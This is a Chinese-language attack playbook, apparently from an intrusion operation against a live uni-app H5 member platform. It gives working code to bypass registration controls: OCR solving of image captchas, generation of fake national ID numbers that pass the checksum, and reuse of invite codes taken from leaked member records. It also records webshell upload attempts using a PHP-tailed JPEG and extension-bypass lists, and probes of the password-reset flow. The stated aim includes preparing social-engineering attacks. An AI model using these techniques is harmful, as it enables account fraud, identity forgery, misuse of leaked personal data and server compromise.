# 注册口全自动打通 + 上传点 getshell 判定（2026-11 xx6 / uni-app H5 实测）

适用：uni-app / Vue H5 会员盘（`pages-login-register` 这类语义化 chunk 的站）。目标是「造一个可用账号」，
用于测新用户视角、测上传原语、或喂后续社工面。**不是**拿它刷会员数据（自注册号没有下线）。

## 1. 从注册页 chunk 读字段契约（不要猜）

`static/js/pages-login-register.<hash>.js` 里写死：

```js
form: { phone:"", password:"", password1:"", realname:"",
        yzm:"", yzmid:(new Date).getTime(), cardno:"", share_code:"" }
captchaSrc: window.getSafeApiDomain() + "/captcha/" + this.form.yzmid
```

⇒ 注册四要素：**图形码 yzm + 时间戳 yzmid + 邀请码 share_code + 姓名/身份证**。**没有短信**。

## 2. 图形码直接 GET，ddddocr 100%

```python
yzmid = str(int(time.time()*1000))
r = S.get(base.rstrip('/') + '/captcha/' + yzmid)   # 130x40 PNG, ~1.2KB
code = ddddocr.DdddOcr(show_ad=False).classification(r.content)
```

实测 3/3 全对（3879 / 5805 / 9723）。captcha 与 yzmid 绑定，不能跨 yzmid 复用。

## 3. 合成身份证（只需要校验位对）

平台只校验 18 位 + 校验位，不查真伪（真伪核验在实名审核那步）：

```python
body = "110101" + "19900101" + "%03d" % random.randint(1,999)
w = [7,9,10,5,8,4,2,1,6,3,7,9,10,5,8,4,2]
chk = "10X98765432"[sum(int(body[i])*w[i] for i in range(17)) % 11]
cardno = body + chk
```

## 4. share_code 从泄漏档案取（6 位）

会员档案里的 `code` 字段就是邀请码（6 位数字）。随便取一条已泄漏档案的 `code` 即可通过注册校验。
没有 share_code 时先 `check_phone` 一个未注册号 + 试空串，看是否允许无邀请码注册。

## 5. 实测结果

```
POST /api/index/reg {site, phone, password, password1, realname, cardno, yzm, yzmid, share_code}
→ {"code":1,"data":{"token":"...","is_auth":0},"msg":"successful"}
```

新账号 `is_auth=0`（未实名），member_id 即当前 id 上界（xx6: 81089）。
**注意**：注册成功 ≠ 能拿数据；自注册号团队为空，`is_auth=0` 只能用来测上传/新用户视角。

## 6. 上传点 getshell 判定矩阵（同一案实测，全阴性）

入口：`POST /api/user/authadd`（multipart）

- 文件字段：`sfzz_image` / `sfzf_image`（**不是** file/upload/image）
- 文本字段：`token, site, realname, cardno, phone, country, address`（少一个 → 「请填写完整信息」）

判定顺序（每条都实跑）：

| 步骤 | 结果 |
|---|---|
| 120×80 或伪造 jpeg 字节 | 「图片异常，请重新上传」→ **必须真图**（640×480 JPEG + quality 85 通过） |
| 内容 = JPEG + `<?php ...?>` 尾缀，名 `x.jpg` | 通过，但存成 `/uploads/<16hex>/<md5>.jpg`（服务端改名 + 强制 .jpg） |
| 扩展名 `x.php` / `.pHp` / `.phtml` / `.php5` / `.phar` / `.shtml` / `.jsp` | 全部「图片异常」→ **扩展名白名单只放 jpg** |
| `.JPG` 大写 | 通过，同样存成 md5.jpg |

⇒ 结论：**改名 + 白名单双保险，上传面无法 getshell**。要读 `env.php` 只能从别处找文件读原语。

## 7. 改密/找回：全部要旧密码

- 「忘记密码」入口最终路由到 `/pages/mine/account/loginPassword`（改密页）
- 实际接口：`POST /api/user/update_pass {old_pass, new_pass}` → **需要旧密码**
- 没有短信重置、没有邮箱重置；`send_sms` 回显的 code 塞进 `forgetpassword` 恒回「验证码错误」

⇒ **不存在「任意账号改密」链路**，别在这条上排期。
